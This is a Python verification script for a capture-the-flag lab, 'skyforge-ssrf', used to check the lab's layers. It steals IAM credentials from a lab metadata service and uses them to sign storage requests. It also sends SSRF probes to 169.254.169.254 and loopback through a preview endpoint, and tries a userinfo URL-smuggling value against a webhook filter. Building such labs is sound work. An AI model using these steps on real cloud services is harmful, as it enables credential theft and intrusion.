"""Per-layer checks for skyforge-ssrf (throwaway). Run in the labtest solver container.

  MODE=cloud   on <project>_cloud: metadata token rule and bucket policy, bypassing the link preview.
  MODE=default on <project>_default: the webhook decoy refuses internal targets; internal names don't resolve.
  MODE=probes  on <project>_default: generic SSRF probes through the preview (169.254.169.254, loopback, ...).
Prints no flag values (only whether one is present).
"""
import hashlib
import hmac
import json
import os
import re
import socket
import time
from urllib.parse import urlencode

import requests

FLAG_RE = re.compile(r"IAV\{[0-9a-f]{32}\}")
mode = os.environ["MODE"]
M, S = "http://metadata.skyforge.internal", "http://storage.skyforge.internal"


def show(label, r):
    print(f"{label}: HTTP {r.status_code} | flag present: {bool(FLAG_RE.search(r.text))} | {r.text[:90].strip()!r}")


if mode == "cloud":
    show("metadata GET user-data, no token", requests.get(f"{M}/latest/user-data", timeout=5))
    show("metadata PUT token with X-Forwarded-For", requests.put(
        f"{M}/latest/api/token", headers={"X-Skyforge-Metadata-Token-TTL-Seconds": "60", "X-Forwarded-For": "192.0.2.10"}, timeout=5))
    tok = requests.put(f"{M}/latest/api/token", headers={"X-Skyforge-Metadata-Token-TTL-Seconds": "60"}, timeout=5).text
    h = {"X-Skyforge-Metadata-Token": tok}
    show("metadata GET user-data, with token", requests.get(f"{M}/latest/user-data", headers=h, timeout=5))
    role = requests.get(f"{M}/latest/meta-data/iam/security-credentials/", headers=h, timeout=5).text.split()[0]
    creds = requests.get(f"{M}/latest/meta-data/iam/security-credentials/{role}", headers=h, timeout=5).json()
    show("storage list public-assets, anonymous", requests.get(f"{S}/public-assets/", timeout=5))
    show("storage list skyforge-backups, anonymous", requests.get(f"{S}/skyforge-backups/", timeout=5))
    exp = str(int(time.time()) + 300)

    def signed(path, secret=creds["SecretAccessKey"]):
        sig = hmac.new(secret.encode(), f"GET\n{path}\n{exp}".encode(), hashlib.sha256).hexdigest()
        return f"{S}{path}?" + urlencode({"X-Sky-Credential": creds["AccessKeyId"], "X-Sky-Security-Token": creds["Token"],
                                          "X-Sky-Expires": exp, "X-Sky-Signature": sig})
    show("storage list public-assets, signed", requests.get(signed("/public-assets/"), timeout=5))
    show("storage get break-glass, bad signature", requests.get(signed("/skyforge-backups/ops/break-glass.txt", "wrong"), timeout=5))
elif mode == "probes":  # what a generic scanner sees through the preview (D1-8 notes in lab.yaml)
    for url in ("http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:8080/healthz", "http://web:8080/",
                "http://metadata.skyforge.internal/latest/meta-data/"):
        t0 = time.time()
        r = requests.post("http://web:8080/preview", json={"url": url}, timeout=30)
        body = r.json()
        shown = body.get("error") or f"status={body.get('status')} text={body.get('text', '')[:60]!r}"
        print(f"preview {url}: HTTP {r.status_code} in {time.time() - t0:.1f}s | {shown}")
else:
    for host in ("metadata.skyforge.internal", "storage.skyforge.internal"):
        try:
            print(f"resolve {host} from the default network: {socket.gethostbyname(host)}")
        except socket.gaierror as exc:
            print(f"resolve {host} from the default network: FAILS ({exc.strerror})")
    for url in ("http://metadata.skyforge.internal/latest/user-data",
                "https://hooks.skyforge.example@metadata.skyforge.internal/latest/user-data",
                "https://metadata.skyforge.internal/latest/user-data",
                "https://hooks.skyforge.example:8443/x",
                "https://hooks.skyforge.example/ping"):
        r = requests.post("http://web:8080/api/webhook-test", json={"url": url}, timeout=10)
        print(f"webhook-test {url}: HTTP {r.status_code} {json.dumps(r.json())}")
